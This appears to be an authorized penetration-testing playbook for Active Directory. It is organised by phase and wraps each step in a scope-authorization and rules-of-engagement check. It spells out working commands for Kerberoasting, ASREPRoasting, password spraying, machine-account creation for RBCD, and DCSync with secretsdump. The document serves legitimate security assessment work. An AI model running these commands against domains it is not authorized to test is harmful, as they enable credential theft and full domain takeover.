# Playbook: Active Directory tradecraft

AD assessments invert the usual order — the directory *is* the
target, and most value comes from graph analysis (attack paths)
rather than single exploits. Phases: **enum → path analysis →
exploit → postex**. Same contract as every playbook: authorize →
runtool → evidence → finding.

> Prerequisites: validated AUTH.md whose scope covers the domain
> (domain name, DC IPs, CIDRs — `scope.py validate` must accept
> domain targets), domain credentials or a foothold, and ROE
> classes permitting `enum`/`exploit` against directory services.
> BloodHound collection is `enum`; coercion and ticket attacks are
> `exploit`; DCSync/ Golden Ticket territory is `postex` + usually
> `destructive`.

---

## Phase 0 — domain orientation (action class: `enum`)

Passive-first: what does the domain advertise?

```bash
# unauthenticated LDAP/DNS enum — low-and-slow, enum class
python3 skills/scope.py --engagement <eng> --action=authorize \
    --targets corp.example --action-class enum --tool enum4linux
python3 skills/runtool.py --engagement <eng> --decision d-NNNN -- \
    enum4linux-ng -A corp.example -u '' -p ''

python3 skills/scope.py --engagement <eng> --action=authorize \
    --targets corp.example --action-class enum --tool ldapsearch
python3 skills/runtool.py --engagement <eng> --decision d-NNNN -- \
    ldapsearch -x -H ldap://dc01.corp.example -b "DC=corp,DC=example"
```

Also `enum`: null/session SMB checks (`enum4linux`, `netexec` SMB
signing check), DNS zone transfers (`dig axfr`), certificate
transparency for internal hostnames.

**Artifact → finding:** domain functional level, DC list, signing
policy (NTLM relay viability!), users/groups/computers counts →
`F-001-enum-ad-surface`.

## Phase 1 — attack-path mapping (action class: `enum`)

BloodHound collection is read-only graph building — `enum`, with
rate limits applying. Collect from every domain-joined host you can
reach.

```bash
python3 skills/scope.py --engagement <eng> --action=authorize \
    --targets corp.example --action-class enum --tool bloodhound-python
python3 skills/runtool.py --engagement <eng> --decision d-NNNN -- \
    bloodhound-python -d corp.example -u svc_read -p '<pass>' -c All

# or SharpHound on a Windows foothold
python3 skills/scope.py --engagement <eng> --action=authorize \
    --targets <win-host> --action-class enum --tool sharphound
python3 skills/runtool.py --engagement <eng> --decision d-NNNN -- \
    .\SharpHound.exe -c All
```

**Analysis is offline** — ingest the JSON into BloodHound locally,
find shortest paths to Domain Admin / Enterprise Admin / sensitive
OUs. The *path list* is your scenario checklist: each edge becomes a
planned exploit attempt, not a finding yet.

**Artifact → finding:** "DC01 reachable via 3-edge path through
WS01 → FILESRV delegation" → draft finding once the path is *proven*
end-to-end; until then it lives in the report's attack-surface notes.

## Phase 2 — credential & ticket attacks (action class: `exploit`)

Each technique is a separate decision — they differ in noise,
preconditions, and detection surface.

```bash
# Kerberoast — any domain user; roastable = SPN accounts
python3 skills/scope.py --engagement <eng> --action=authorize \
    --targets corp.example --action-class exploit --tool impacket-GetUserSPNs
python3 skills/runtool.py --engagement <eng> --decision d-NNNN -- \
    GetUserSPNs.py corp.example/user:pass -request

# ASREPRoast — users with "Do not require Kerberos preauth"
python3 skills/scope.py --engagement <eng> --action=authorize \
    --targets corp.example --action-class exploit --tool impacket-GetNPUsers
python3 skills/runtool.py --engagement <eng> --decision d-NNNN -- \
    GetNPUsers.py corp.example/ -usersfile users.txt -no-pass

# password spraying — noisy; respect rate_limit.enum/exploit
python3 skills/scope.py --engagement <eng> --action=authorize \
    --targets corp.example --action-class exploit --tool netexec
python3 skills/runtool.py --engagement <eng> --decision d-NNNN -- \
    nxc smb <dc> -u users.txt -p 'Winter2026!' --continue-on-success
```

Offline cracking (hashcat/john) is `passive`-class work on *your*
machine — the target sees nothing; authorize it against no target or
skip scope entirely since it's local compute. Cracked creds →
`exploit`-class reuse attempts against the actual services.

**Artifact → finding:** cracked service-account password → verify as
vuln finding (weak SPN account / no-preauth user). Keep TGS/AS-REP
hashes in evidence — they're credentials, redact downstream.

## Phase 3 — delegation & coercion (action class: `exploit`)

- **Unconstrained/constrained delegation abuse**: captured or
  forged tickets — `exploit` to capture, `postex` to use
- **Resource-based constrained delegation (RBCD)**: write
  `msDS-AllowedToActOnBehalfOfOtherIdentity` → S4U2Self+S4U2Proxy →
  service ticket. Each LDAP write and ticket use is its own decision.
- **NTLM relay** (if SMB signing is off — check Phase 0):
  `exploit`-class coercion (`PetitPotam`/`PrinterBug`/`DFSCoerce`)
  + relay to LDAP/ADCS/SMB. Coercion attempts are noisy — batch
  them under one decision only if ROE permits; prefer per-target.

```bash
python3 skills/scope.py --engagement <eng> --action=authorize \
    --targets <dc-ip> --action-class exploit --tool impacket-addcomputer
python3 skills/runtool.py --engagement <eng> --decision d-NNNN -- \
    addcomputer.py corp.example/user:pass -computer-name 'PWN$' \
    -computer-pass 'Pwned123!' -dc-ip <dc-ip>
```

## Phase 4 — tier-0 & impact proof (action class: `postex`, gated)

DCSync, Golden/Silver tickets, AdminSDHolder persistence, DC
compromise proof — `postex` minimum, `destructive` for anything that
persists. Most ROEs require the human gate file for every one of
these.

- **DCSync proof**: `secretsdump.py` with DA-equivalent rights —
  one decision, captured hashes as evidence
- **Golden ticket**: requires krbtgt hash — forging a TGT is
  `postex`; *using* it against a host is another `postex` decision
- **Impact narrative**: the report cites the shortest proven path
  (Phase 1 graph + Phase 2-4 decisions) — that's the "how far did
  we get" story

```bash
python3 skills/scope.py --engagement <eng> --action=authorize \
    --targets <dc-ip> --action-class postex --tool impacket-secretsdump
python3 skills/runtool.py --engagement <eng> --decision d-NNNN -- \
    secretsdump.py corp.example/DA:pass@<dc-ip>
```

## Egress & OPSEC notes for AD

- Domain controllers and DC locators are usually on internal IPs —
  `source.egress: [direct]` covers lab/VPN scopes; external AD
  assessments may need `proxy:<name>` for C2-adjacent tooling.
- BloodHound/enum4linux/netexec are chatty — ROE `rate_limit.enum`
  applies per-host; the token bucket in runtool enforces it.
- Kerberoasting and spraying generate 4625/4768 noise — prefer
  targeted roasting (known SPN accounts) over domain-wide sprays
  unless ROE explicitly permits noise.

## Habit → contract mapping

| AD tradecraft habit | Contract equivalent |
|---|---|
| "Collect everything with SharpHound" | one `enum` decision per host |
| "Roast every SPN account" | one `exploit` decision per technique |
| "Spray the password list" | `exploit` decision; rate limiter applies |
| "Write the RBCD attribute" | `exploit` (LDAP write) — verify class in ROE |
| "DCSync to prove impact" | `postex` or `destructive` + human gate |
| "Golden ticket for persistence" | `postex` + `destructive`; never silently |
| Crack hashes offline | local compute — no target contact, no decision needed |

## Quick reference

```bash
# recon the domain
scope.py ... --action-class enum --tool enum4linux|ldapsearch
# map attack paths (per host)
scope.py ... --action-class enum --tool bloodhound-python|sharphound
# roast / spray / relay prep
scope.py ... --action-class exploit --tool impacket-*|netexec
# delegation writes & coercion
scope.py ... --action-class exploit --tool impacket-addcomputer
# tier-0 proof — expect gates
scope.py ... --action-class postex --tool impacket-secretsdump
# freeze
oracle.py --action=halt
```
